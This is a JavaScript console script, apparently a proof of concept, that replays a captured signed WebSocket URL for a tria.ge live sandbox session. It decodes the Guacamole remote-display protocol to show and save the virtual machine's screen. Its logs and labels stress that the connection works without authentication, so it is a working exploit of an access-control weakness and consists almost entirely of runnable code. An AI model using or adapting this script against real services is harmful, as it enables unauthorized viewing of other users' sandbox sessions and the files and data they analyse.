// ================================================================
// TRIAGE GUACAMOLE FULL FIDELITY SCREEN RECONSTRUCTOR v3
// Reverse-engineered from actual tria.ge protocol capture
// ================================================================
// PASTE THIS ENTIRE SCRIPT INTO THE CONSOLE IN about:blank (INCOGNITO)
// Replace WS_URL with the URL you captured
// ================================================================

(function() {

// ── Replace WS_URL DI SINI ───────────────────────────────────────────
const WS_URL = "wss://tria.ge/live/SAMPLE-ID/SAMPLE-ID-behavioral1?control=false&v=2&timestamp=XXXX&sig=XXXX&thumb=true";
// ────────────────────────────────────────────────────────────────

// ── ACCURATE GUACAMOLE FIELD PARSER ─────────────────────────────
// Format: LENGTH.VALUE,LENGTH.VALUE,...;
// PENTING: LENGTH adalah jumlah karakter VALUE, bukan angka dalam VALUE
function parseFields(instruction) {
  const fields = [];
  let i = 0;
  const s = instruction;

  while (i < s.length) {
    let dot = -1;
    for (let j = i; j < s.length; j++) {
      if (s[j] === '.') { dot = j; break; }
    }
    if (dot === -1) break;

    const len = parseInt(s.substring(i, dot));
    if (isNaN(len) || len < 0) break;

    const val = s.substring(dot + 1, dot + 1 + len);
    fields.push(val);

    i = dot + 1 + len;
    if (i < s.length && (s[i] === ',' || s[i] === ';')) i++;
  }
  return fields;
}

// Split message menjadi instructions — hati-hati: blob data bisa mengandung ';'
// Solusi: parse field by field, track posisi
function splitInstructions(msg) {
  const instructions = [];
  let i = 0;

  while (i < msg.length) {
    // Parse satu instruction
    let instStart = i;
    let fields = [];
    let valid = true;

    while (i < msg.length) {
      // Baca length
      let dot = msg.indexOf('.', i);
      if (dot === -1) { valid = false; break; }

      const lenStr = msg.substring(i, dot);
      const len = parseInt(lenStr);
      if (isNaN(len)) { valid = false; break; }

      const val = msg.substring(dot + 1, dot + 1 + len);
      fields.push(val);
      i = dot + 1 + len;

      if (i >= msg.length) break;

      const sep = msg[i];
      i++; // skip separator

      if (sep === ';') break;    // end of instruction
      if (sep === ',') continue; // next field
      break; // unexpected
    }

    if (fields.length > 0) {
      instructions.push(fields);
    }

    if (!valid) {
      // Skip ke ';' berikutnya
      const next = msg.indexOf(';', i);
      if (next === -1) break;
      i = next + 1;
    }
  }
  return instructions;
}

// ── SETUP DOM ───────────────────────────────────────────────────
document.body.innerHTML = '';
document.body.style.cssText = 'margin:0;padding:0;background:#111;overflow:hidden;';

// Container untuk display
const container = document.createElement('div');
container.style.cssText = 'position:fixed;top:0;left:0;width:100vw;height:100vh;display:flex;align-items:center;justify-content:center;';
document.body.appendChild(container);

// Display canvas — akan di-resize ke resolusi VM aktual
const display = document.createElement('canvas');
display.width  = 1024;
display.height = 768;
display.style.cssText = 'max-width:100vw;max-height:100vh;image-rendering:auto;box-shadow:0 0 20px rgba(0,255,0,0.3);';
container.appendChild(display);
const dctx = display.getContext('2d');
dctx.fillStyle = '#1a1a1a';
dctx.fillRect(0, 0, display.width, display.height);

// HUD overlay
const hud = document.createElement('div');
hud.style.cssText = `
  position:fixed; top:0; left:0; right:0;
  background:rgba(0,0,0,0.7);
  color:#0f0; font:bold 12px monospace;
  padding:4px 8px; z-index:9999;
  display:flex; gap:16px; align-items:center;
`;
document.body.appendChild(hud);

const hudStatus  = document.createElement('span');
const hudRes     = document.createElement('span');
const hudTiles   = document.createElement('span');
const hudFrames  = document.createElement('span');
const hudBytes   = document.createElement('span');
const hudSaveBtn = document.createElement('button');
hudSaveBtn.textContent = '💾 Save';
hudSaveBtn.style.cssText = 'background:#0f0;color:#000;border:none;padding:2px 8px;cursor:pointer;border-radius:3px;font-weight:bold;';

hud.append(hudStatus, hudRes, hudTiles, hudFrames, hudBytes, hudSaveBtn);

hudStatus.textContent  = '⏳ Connecting...';
hudRes.textContent     = 'Res: ?';
hudTiles.textContent   = 'Tiles: 0';
hudFrames.textContent  = 'Frames: 0';
hudBytes.textContent   = 'Data: 0KB';

// ── LAYER SYSTEM ────────────────────────────────────────────────
// Guacamole renders ke off-screen layers, lalu copy ke layer 0 (display)
const layerCanvases = new Map();
const layerCtxs     = new Map();

function ensureLayer(idx, w, h) {
  if (!layerCanvases.has(idx)) {
    const c = document.createElement('canvas');
    c.width  = w  || display.width;
    c.height = h  || display.height;
    layerCanvases.set(idx, c);
    layerCtxs.set(idx, c.getContext('2d'));
  }
  return layerCtxs.get(idx);
}

function getCtx(idx) {
  if (idx === 0) return dctx;
  return layerCtxs.get(idx) || ensureLayer(idx);
}

function getCanvas(idx) {
  if (idx === 0) return display;
  return layerCanvases.get(idx) || layerCanvases.get(ensureLayer(idx) && idx);
}

// ── STATE ───────────────────────────────────────────────────────
let vmWidth = 1024, vmHeight = 768;
let stats = { tiles: 0, frames: 0, bytes: 0 };

// img instruction state — img diikuti oleh blob+end
// Dari observasi tria.ge: img,blob,end bisa dalam 1 message ATAU terpisah
let pendingImg = null;  // { dstLayer, x, y, mime }
let blobData   = {};    // layer → accumulated base64 string

// Untuk decode layer composition
// Tria.ge pakai: img → blob(s) → end pattern
// Setiap 'end' instruction berarti blob untuk layer itu selesai → render

// ── INSTRUCTION HANDLERS ────────────────────────────────────────
function handle(fields) {
  if (!fields || !fields.length) return;
  const op = fields[0];

  switch (op) {

  // ── size: set layer dimensions ─────────────────────────────
  case 'size': {
    // size [layerIndex] [width] [height]
    const layer = parseInt(fields[1]);
    const w     = parseInt(fields[2]);
    const h     = parseInt(fields[3]);

    if (layer === 0) {
      // Layer 0 = display layer → ini resolusi VM yang sebenarnya
      vmWidth  = w;
      vmHeight = h;
      display.width  = w;
      display.height = h;

      // Scale canvas untuk fit viewport
      const scaleX = window.innerWidth  / w;
      const scaleY = (window.innerHeight - 30) / h; // minus HUD
      const scale  = Math.min(scaleX, scaleY);
      display.style.width  = Math.round(w * scale) + 'px';
      display.style.height = Math.round(h * scale) + 'px';

      hudRes.textContent = `Res: ${w}×${h} (${(scale*100).toFixed(0)}%)`;
      console.log(`[SIZE] VM display: ${w}×${h} | scale: ${scale.toFixed(3)}`);
    }

    // Resize layer canvas
    if (layerCanvases.has(layer)) {
      const c = layerCanvases.get(layer);
      // Preserve content saat resize
      const tmp = document.createElement('canvas');
      tmp.width = c.width; tmp.height = c.height;
      tmp.getContext('2d').drawImage(c, 0, 0);
      c.width  = w || vmWidth;
      c.height = h || vmHeight;
      layerCtxs.get(layer).drawImage(tmp, 0, 0);
    }
    break;
  }

  // ── img: start image draw operation ───────────────────────
  case 'img': {
    // img [layer] [channelMask] [dstLayer] [mime] [x] [y]
    // Dari capture tria.ge: fields = img, 0, 14, 0, image/jpeg, 416, 570
    // Tapi format sebenarnya tergantung versi
    // Kita handle kedua kemungkinan

    if (fields.length >= 7) {
      // Standard format: img srcLayer mask dstLayer mime x y
      pendingImg = {
        srcLayer : parseInt(fields[1]),
        mask     : parseInt(fields[2]),
        dstLayer : parseInt(fields[3]),
        mime     : fields[4],
        x        : parseInt(fields[5]),
        y        : parseInt(fields[6]),
      };
    } else if (fields.length >= 5) {
      // Simplified: img layer x y mime
      pendingImg = {
        srcLayer : parseInt(fields[1]),
        mask     : 0x0E,
        dstLayer : parseInt(fields[1]),
        mime     : fields[4] || 'image/jpeg',
        x        : parseInt(fields[2]),
        y        : parseInt(fields[3]),
      };
    }
    break;
  }

  // ── blob: accumulate image data ────────────────────────────
  case 'blob': {
    // blob [layer] [base64data]
    if (fields.length >= 3) {
      const layer = parseInt(fields[1]);
      if (!blobData[layer]) blobData[layer] = '';
      blobData[layer] += fields[2];
    }
    break;
  }

  // ── end: commit image to layer ─────────────────────────────
  case 'end': {
    // end [layer]
    if (fields.length >= 2 && pendingImg) {
      const layer = parseInt(fields[1]);
      const b64   = blobData[layer];
      delete blobData[layer];

      if (b64 && b64.length > 50) {
        const img  = pendingImg;
        pendingImg = null;

        const el   = new Image();
        const mime = img.mime || 'image/jpeg';
        const x    = img.x || 0;
        const y    = img.y || 0;
        const dst  = img.dstLayer;
        const src  = img.srcLayer;

        el.onload = () => {
          // 1. Draw ke src layer
          const srcCtx = getCtx(src);
          srcCtx.drawImage(el, x, y);

          // 2. Jika dst berbeda dari src, composite ke dst
          if (dst !== src) {
            const dstCtx = getCtx(dst);
            dstCtx.drawImage(el, x, y);
          }

          // 3. Jika dst atau src adalah layer 0, sudah selesai
          // Jika bukan, composite layer ke display
          if (dst !== 0 && src !== 0) {
            const dstCanvas = layerCanvases.get(dst);
            if (dstCanvas) dctx.drawImage(dstCanvas, 0, 0);
          }

          stats.tiles++;
          hudTiles.textContent = `Tiles: ${stats.tiles}`;
        };

        el.onerror = () => {
          // Fallback: langsung draw ke display dari koordinat
          const el2 = new Image();
          el2.onload = () => { dctx.drawImage(el2, x, y); stats.tiles++; };
          el2.src = `data:${mime};base64,${b64}`;
        };

        el.src = `data:${mime};base64,${b64}`;
      }
    }
    break;
  }

  // ── copy: blit region antara layers ───────────────────────
  case 'copy': {
    // copy [srcLayer] [srcX] [srcY] [srcW] [srcH] [channelMask] [dstLayer] [dstX] [dstY]
    if (fields.length >= 10) {
      const srcL = parseInt(fields[1]);
      const sx   = parseInt(fields[2]);
      const sy   = parseInt(fields[3]);
      const sw   = parseInt(fields[4]);
      const sh   = parseInt(fields[5]);
      // fields[6] = channelMask (skip)
      const dstL = parseInt(fields[7]);
      const dx   = parseInt(fields[8]);
      const dy   = parseInt(fields[9]);

      ensureLayer(srcL, vmWidth, vmHeight);
      const srcCanvas = srcL === 0 ? display : layerCanvases.get(srcL);
      const dstCtx    = getCtx(dstL);

      if (srcCanvas) {
        dstCtx.drawImage(srcCanvas, sx, sy, sw, sh, dx, dy, sw, sh);
        // Jika dst bukan display, composite ke display
        if (dstL !== 0) {
          const dstCanvas = layerCanvases.get(dstL);
          if (dstCanvas) dctx.drawImage(dstCanvas, 0, 0);
        }
      }
      stats.tiles++;
    }
    break;
  }

  // ── move: reposition layer ─────────────────────────────────
  case 'move': {
    // move [layer] [parent] [x] [y] [z]
    // Untuk full fidelity: seharusnya reposition layer
    // Simplified: redraw layer ke parent pada posisi baru
    if (fields.length >= 6) {
      const layer  = parseInt(fields[1]);
      const parent = parseInt(fields[2]);
      const x      = parseInt(fields[3]);
      const y      = parseInt(fields[4]);

      const lCanvas = layerCanvases.get(layer);
      if (lCanvas) {
        const pCtx = getCtx(parent);
        pCtx.drawImage(lCanvas, x, y);
        if (parent !== 0) {
          const pCanvas = layerCanvases.get(parent);
          if (pCanvas) dctx.drawImage(pCanvas, 0, 0);
        }
      }
    }
    break;
  }

  // ── dispose: clear layer ───────────────────────────────────
  case 'dispose': {
    if (fields.length >= 2) {
      const layer = parseInt(fields[1]);
      if (layer !== 0 && layerCtxs.has(layer)) {
        const c = layerCanvases.get(layer);
        layerCtxs.get(layer).clearRect(0, 0, c.width, c.height);
      }
    }
    break;
  }

  // ── rect + cfill: draw filled rectangle ───────────────────
  case 'rect': {
    // Store pending rect: rect [layer] [x] [y] [w] [h]
    if (fields.length >= 6) {
      handle._pendingRect = {
        layer : parseInt(fields[1]),
        x     : parseInt(fields[2]),
        y     : parseInt(fields[3]),
        w     : parseInt(fields[4]),
        h     : parseInt(fields[5]),
      };
    }
    break;
  }

  case 'cfill': {
    // cfill [channelMask] [layer] [r] [g] [b] [a]
    if (fields.length >= 7 && handle._pendingRect) {
      const r   = parseInt(fields[3]);
      const g   = parseInt(fields[4]);
      const b   = parseInt(fields[5]);
      const a   = parseInt(fields[6]) / 255;
      const rec = handle._pendingRect;
      handle._pendingRect = null;

      const ctx = getCtx(rec.layer);
      ctx.globalAlpha = a;
      ctx.fillStyle   = `rgb(${r},${g},${b})`;
      ctx.fillRect(rec.x, rec.y, rec.w, rec.h);
      ctx.globalAlpha = 1;

      if (rec.layer !== 0) {
        const c = layerCanvases.get(rec.layer);
        if (c) dctx.drawImage(c, 0, 0);
      }
    }
    break;
  }

  // ── sync: frame complete ───────────────────────────────────
  case 'sync': {
    stats.frames++;
    hudFrames.textContent = `Frames: ${stats.frames}`;
    hudBytes.textContent  = `Data: ${(stats.bytes/1024).toFixed(0)}KB`;

    // Setiap sync, pastikan semua layer ter-composite ke display
    // Ini penting untuk layered rendering
    layerCanvases.forEach((canvas, idx) => {
      if (idx !== 0) {
        // Hanya composite layer yang punya content
        const ctx = layerCtxs.get(idx);
        if (ctx) dctx.drawImage(canvas, 0, 0);
      }
    });
    break;
  }

  // ── cursor: update cursor ──────────────────────────────────
  case 'cursor': {
    // cursor [cursorHotspotX] [cursorHotspotY] [srcLayer] [srcX] [srcY] [w] [h]
    // Skip — read-only viewer
    break;
  }

  // ── name: connection name ──────────────────────────────────
  case 'name': {
    if (fields[1]) {
      document.title = `[UNAUTH] ${fields[1]}`;
      console.log(`[NAME] ${fields[1]}`);
    }
    break;
  }

  // ── error ──────────────────────────────────────────────────
  case 'error': {
    console.warn('[GUAC ERROR]', fields[1], 'Code:', fields[2]);
    break;
  }

  // ── select/connect: Guacamole tunnel handshake ─────────────
  case 'select':
  case 'connect':
  case 'args':
  case 'required':
    // Handshake instructions — log tapi tidak perlu dihandle untuk viewer
    console.log(`[HANDSHAKE] ${op}:`, fields.slice(1).join(', '));
    break;
  }
}

// ── WEBSOCKET ──────────────────────────────────────────────────
console.log('%c[AUTH CHECK]', 'color:lime;font-weight:bold',
  'Cookies:', document.cookie || 'EMPTY — UNAUTHENTICATED ✅');

const ws = new WebSocket(WS_URL);

ws.onopen = () => {
  hudStatus.style.color = '#0f0';
  hudStatus.textContent = '🔗 CONNECTED (no auth)';
  console.log('%c[+] WebSocket CONNECTED without authentication', 'color:lime;font-weight:bold');
  console.log('[+] Cookies:', document.cookie || 'NONE ✅');
};

ws.onmessage = (e) => {
  stats.bytes += e.data.length;
  
  try {
    const instructions = splitInstructions(e.data);
    instructions.forEach(fields => handle(fields));
  } catch(err) {
    // Silent — malformed instruction
  }
};

ws.onerror = (e) => {
  hudStatus.style.color = '#f00';
  hudStatus.textContent = '❌ ERROR';
  console.error('[-] WS Error:', e);
};

ws.onclose = (e) => {
  hudStatus.style.color = '#fa0';
  hudStatus.textContent = `⚠️ CLOSED (${e.code})`;
  console.log(`[-] WS Closed: ${e.code} | Final stats: ${stats.tiles} tiles, ${stats.frames} frames, ${(stats.bytes/1024).toFixed(0)}KB`);
};

// ── SAVE FUNCTION ──────────────────────────────────────────────
function saveCapture() {
  // Save display canvas
  const a   = document.createElement('a');
  a.download = `vm_unauth_${vmWidth}x${vmHeight}_${Date.now()}.png`;
  a.href     = display.toDataURL('image/png');
  a.click();
  console.log(`[SAVED] ${vmWidth}×${vmHeight} | Tiles:${stats.tiles} | Frames:${stats.frames} | ${(stats.bytes/1024).toFixed(0)}KB`);
}

hudSaveBtn.onclick = saveCapture;
window.saveCapture = saveCapture;
window.wsStats     = () => console.table(stats);
window.wsClose     = () => ws.close();
window.wsLayers    = () => {
  console.log('Active layers:', [...layerCanvases.keys()]);
  layerCanvases.forEach((c, i) => console.log(`  Layer ${i}: ${c.width}×${c.height}`));
};

console.log('%c[*] Guacamole Reconstructor v3 loaded', 'color:cyan;font-weight:bold');
console.log('[*] Commands: saveCapture() | wsStats() | wsClose() | wsLayers()');
console.log('[*] Atau klik tombol 💾 Save di HUD');

})();
